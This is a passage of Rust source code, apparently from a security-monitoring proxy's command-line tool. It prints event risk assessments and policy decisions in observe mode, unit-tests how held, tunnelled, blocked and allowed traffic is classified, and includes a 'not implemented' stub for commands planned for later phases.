        println!("{}", serde_json::to_string_pretty(result)?);
        return Ok(());
    }
    println!(
        "event        {} ({})",
        result.event.summary(),
        result.event.event_id
    );
    if let Some(path) = result.event.feature_str("path") {
        println!("{:<12}{}", "path", path);
    }
    if let Some(sha256) = result.event.feature_str("sha256") {
        println!("{:<12}{}", "sha256", sha256);
    }
    println!(
        "{:<12}{} (risk {:.1}, confidence {:.2}, uncertainty {:.2})",
        "decision",
        result.decision().as_str(),
        result.assessment.risk_score,
        result.assessment.confidence,
        result.assessment.uncertainty
    );
    println!("{:<12}{}", "analysis", result.assessment.analysis_source);
    if result.outcome.matched_rule_ids.is_empty() {
        println!("{:<12}none", "matched");
    } else {
        println!(
            "{:<12}{}",
            "matched",
            result.outcome.matched_rule_ids.join(", ")
        );
    }
    println!("{:<12}{}", "reason", result.outcome.reason);
    if result.outcome.analysis_failure {
        println!("{:<12}analysis failed for this event type", "WARNING");
    }
    println!("note         observe mode — decision recorded, nothing blocked");
    Ok(())
}

#[cfg(test)]
mod traffic_state_tests {
    use super::*;

    fn record() -> TransactionRecord {
        TransactionRecord::new(
            "tx-test",
            "127.0.0.1",
            "forward",
            "plain",
            "example.test",
            443,
        )
    }

    #[test]
    fn hold_is_visible_but_not_a_block() {
        let mut row = record();
        row.request_decision = Some(PolicyDecision::Hold);
        assert_eq!(traffic_state(&row), TrafficState::Held);
        assert_ne!(traffic_state(&row), TrafficState::Blocked);
    }

    #[test]
    fn tunnel_is_uninspected_not_allowed() {
        let mut row = record();
        row.tls_mode = "tunnel".to_string();
        assert_eq!(traffic_state(&row), TrafficState::Uninspected);
        assert_ne!(traffic_state(&row), TrafficState::Allowed);
    }

    #[test]
    fn a_block_wins_over_a_hold_or_tunnel() {
        let mut row = record();
        row.request_decision = Some(PolicyDecision::Block);
        row.response_decision = Some(PolicyDecision::Hold);
        row.tls_mode = "tunnel".to_string();
        assert_eq!(traffic_state(&row), TrafficState::Blocked);
    }

    #[test]
    fn a_completed_plain_transaction_is_allowed() {
        let mut row = record();
        row.status = "completed".to_string();
        row.request_decision = Some(PolicyDecision::Allow);
        assert_eq!(traffic_state(&row), TrafficState::Allowed);
    }
}

#[cfg_attr(target_os = "macos", allow(dead_code))]
fn not_implemented(
    command: &str,
    phase: u8,
    why: &str,
    _limit: usize,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    if json {
        println!(
            "{}",
            serde_json::json!({
                "command": command,
                "status": "not_implemented",
                "phase": phase,
                "detail": why,
            })
        );
    } else {
        println!("{command}: NOT IMPLEMENTED");
        println!("  {why}");
        println!("  scheduled for Phase {phase}");
    }
    Ok(EXIT_NOT_IMPLEMENTED)
}
